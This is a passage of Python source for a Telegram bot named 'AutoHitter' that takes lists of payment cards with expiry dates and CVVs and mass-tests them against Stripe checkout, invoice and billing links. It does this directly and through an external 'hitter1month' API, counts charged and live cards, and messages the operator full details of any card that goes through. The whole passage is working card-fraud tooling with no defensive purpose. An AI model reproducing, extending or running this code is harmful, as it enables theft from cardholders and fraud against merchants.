        card_line = f"\n💳 <code>{esc(current_card_disp)}</code>" if current_card_disp else ""
        text = (
            f"━━━━━━━━━━━━━━━\n"
            f"🔄 <b>MASS HIT</b> — {current_i}/{total}{card_line}\n"
            f"━━━━━━━━━━━━━━━\n\n"
            f"✅ <b>{charged}</b> Charged  ❌ <b>{declined}</b> Declined  🔐 <b>{threed}</b> 3DS  ⚠️ <b>{errors}</b> Err\n\n"
            + (f"<b>Results:</b>\n{log_section}" if log_section else "")
        )
        await safe_edit(status_msg, text)

    for i, (cc_str, card) in enumerate(valid_cards, 1):
        if user_sessions.get(uid, {}).get("stop_mass"):
            break

        card_display = f"{card['cc']}|{card['month']}|{card['year']}|{card['cvv']}"
        await update_status(i, card_display)

        result = await charge_card(card, checkout_data)
        bin_info = get_bin_info(card['cc'])

        if result["status"] == "CHARGED":
            charged += 1
            record_hit(update.effective_user, card_display, checkout_data, bin_info, result, "/mass")
            # Send charged card as a separate success message
            await safe_send(update, fmt_charged(card_display, checkout_data, bin_info, result))
            log_lines.append(f"✅ <code>{esc(card_display)}</code> — Charged! ({result['time']}s)")
        elif result["status"] == "3DS":
            threed += 1
            log_lines.append(fmt_declined_line(card_display, result["status"], result["response"], bin_info, result["time"]))
        elif result["status"] == "ERROR":
            errors += 1
            log_lines.append(fmt_declined_line(card_display, result["status"], result["response"], bin_info, result["time"]))
        else:
            declined += 1
            log_lines.append(fmt_declined_line(card_display, result["status"], result["response"], bin_info, result["time"]))

    stopped = user_sessions.get(uid, {}).get("stop_mass", False)
    final_log = "\n".join(log_lines[-MAX_LOG:]) if log_lines else ""
    await safe_edit(status_msg,
        f"━━━━━━━━━━━━━━━\n"
        f"{'🛑' if stopped else '✅'} <b>MASS HIT {'STOPPED' if stopped else 'COMPLETE'}</b>\n"
        f"━━━━━━━━━━━━━━━\n\n"
        f"📊 <b>Processed:</b> {min(len(valid_cards), charged+declined+threed+errors)}/{total}\n"
        f"✅ <b>Charged:</b> {charged}\n"
        f"❌ <b>Declined:</b> {declined}\n"
        f"🔐 <b>3DS:</b> {threed}\n"
        f"⚠️ <b>Errors:</b> {errors}\n"
        + (f"\n<b>Last results:</b>\n{final_log}\n" if final_log else "")
        + f"\n━━━━━━━━━━━━━━━\n"
        f"<b>Gateway:</b> Stripe Co (Beta) | <b>Dev:</b> Zangi"
    )

async def run_hitter_api(update: Update, gate: str):
    """
    Shared handler for /co, /inv, /bill.
    Parses  /cmd <url> <cards — one per line>  and calls hitter1month API.
    """
    uid = update.effective_user.id
    text = update.message.text or ""
    parts = text.split(maxsplit=2)

    if len(parts) < 3:
        await safe_send(update,
            f"⚠️ Usage: /{gate} <code>&lt;stripe_url&gt;</code> <code>&lt;card|mm|yy|cvv&gt;</code>\n\n"
            f"For multiple cards put each on a new line after the URL."
        )
        return

    url = parts[1].strip()
    cards = [c.strip() for c in parts[2].split("\n") if c.strip()]

    if not cards:
        await safe_send(update, "❌ No valid cards provided.")
        return

    total = len(cards)
    wait_msg = await safe_send(update,
        f"⏳ Hitting <b>{total}</b> card(s) via hitter1month...\n"
        f"<i>0/{total} done</i>"
    )

    results = []
    charged_count = 0
    live_count = 0

    icons = {
        "charged": "✅", "approved": "✅", "live": "⚡",
        "live_declined": "❌", "dead": "💀", "error": "⚠️"
    }

    hitter_headers = {
        "X-API-Key": HITTER_API_KEY,
        "Content-Type": "application/json",
    }

    def build_progress():
        dead = len(results) - charged_count - live_count
        header = (
            f"⏳ <b>{len(results)}/{total}</b> done — "
            f"✅ {charged_count} | ⚡ {live_count} | 💀 {dead}\n"
            f"━━━━━━━━━━━━━━━\n"
        )
        rows = []
        for r in results:
            icon = icons.get(r["status"], "❓")
            t = f" ({r['elapsed']:.1f}s)" if r["elapsed"] else ""
            rows.append(f"{icon} <code>{esc(r['card'])}</code>\n   ↳ {esc(r['message'])}{t}")
        return header + "\n".join(rows)

    hit_card = None  # the card that got charged/approved
    stopped = False

    # initialise stop flag for this user
    if uid not in user_sessions:
        user_sessions[uid] = {}
    user_sessions[uid]["stop_mass"] = False

    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=130)) as session:
        for idx, card in enumerate(cards, 1):

            # respect /stop
            if user_sessions.get(uid, {}).get("stop_mass"):
                stopped = True
                break

            payload = {
                "url": url,
                "card": card,
                "session_cache": hitter_session_cache.get(uid),
            }

            try:
                async with session.post(
                    f"{HITTER_API_URL}/hit/{gate}",
                    json=payload,
                    headers=hitter_headers,
                ) as r:
                    resp = await r.json()

                if resp.get("session_cache"):
                    hitter_session_cache[uid] = resp["session_cache"]

                status = resp.get("status", "error")
                message = resp.get("message", "Unknown")
                elapsed = resp.get("elapsed", 0)

                if status in ("charged", "approved"):
                    charged_count += 1
                elif status == "live":
                    live_count += 1

                results.append({"card": card, "status": status, "message": message, "elapsed": elapsed})

            except Exception as e:
                status = "error"
                message = str(e)[:60]
                elapsed = 0
                results.append({"card": card, "status": status, "message": message, "elapsed": elapsed})

            # Update progress message after each card
            try:
                progress_text = build_progress()
                if len(progress_text) > 4000:
                    progress_text = progress_text[:3980] + "\n… (truncated)"
                await wait_msg.edit_text(progress_text, parse_mode="HTML")
            except Exception:
                pass

            # Stop as soon as a card is successfully charged/approved
            if status in ("charged", "approved"):
                hit_card = {"card": card, "message": message, "elapsed": elapsed}
                break

    # ── Send success alert if a card hit ──────────────────────────────────
    if hit_card:
        parts_c = hit_card["card"].split("|")
        cc  = parts_c[0] if len(parts_c) > 0 else "?"
        mm  = parts_c[1] if len(parts_c) > 1 else "?"
        yy  = parts_c[2] if len(parts_c) > 2 else "?"
        cvv = parts_c[3] if len(parts_c) > 3 else "?"
        t   = f" ({hit_card['elapsed']:.1f}s)" if hit_card["elapsed"] else ""
        remaining = total - len(results)
        await safe_send(update,
            f"━━━━━━━━━━━━━━━\n"
            f"✅ <b>CHARGED!</b>\n"
            f"━━━━━━━━━━━━━━━\n\n"
            f"💳 <b>Card:</b> <code>{esc(cc)}</code>\n"
            f"📅 <b>Exp:</b> {esc(mm)}/{esc(yy)}\n"
            f"🔐 <b>CVV:</b> {esc(cvv)}\n\n"
            f"💬 <b>Response:</b> {esc(hit_card['message'])}{t}\n"
            f"🌐 <b>Gate:</b> {gate.upper()}\n\n"
            f"🛑 Stopped — <b>{remaining}</b> card(s) skipped\n"
            f"━━━━━━━━━━━━━━━\n"
            f"<b>Dev:</b> Zangi"
        )
        return

    # ── No hit — final summary ────────────────────────────────────────────
    dead_count = total - charged_count - live_count
    label = "🛑 STOPPED" if stopped else "📊 Done"
    final = (
        f"{label} — <b>{len(results)}/{total}</b> card(s)\n"
        f"✅ Charged: <b>{charged_count}</b> | ⚡ Live: <b>{live_count}</b> | 💀 Dead: <b>{dead_count}</b>\n"
        f"━━━━━━━━━━━━━━━\n"
    )
    rows = []
    for r in results:
        icon = icons.get(r["status"], "❓")
        t = f" ({r['elapsed']:.1f}s)" if r["elapsed"] else ""
        rows.append(f"{icon} <code>{esc(r['card'])}</code>\n   ↳ {esc(r['message'])}{t}")
    final += "\n".join(rows) + f"\n━━━━━━━━━━━━━━━\n<b>Dev:</b> Zangi"

    if len(final) > 4000:
        final = final[:3980] + "\n… (truncated)"

    try:
        await wait_msg.edit_text(final, parse_mode="HTML")
    except Exception:
        await safe_send(update, final)


async def cmd_co(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await run_hitter_api(update, "checkout")


async def cmd_inv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await run_hitter_api(update, "invoice")


async def cmd_bill(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await run_hitter_api(update, "billing")


def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("ah", cmd_ah))
    app.add_handler(CommandHandler("info", cmd_info))
    app.add_handler(CommandHandler("chk", cmd_chk))
    app.add_handler(CommandHandler("mass", cmd_mass))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("co", cmd_co))
    app.add_handler(CommandHandler("inv", cmd_inv))
    app.add_handler(CommandHandler("bill", cmd_bill))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    print("AutoHitter Bot started...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()

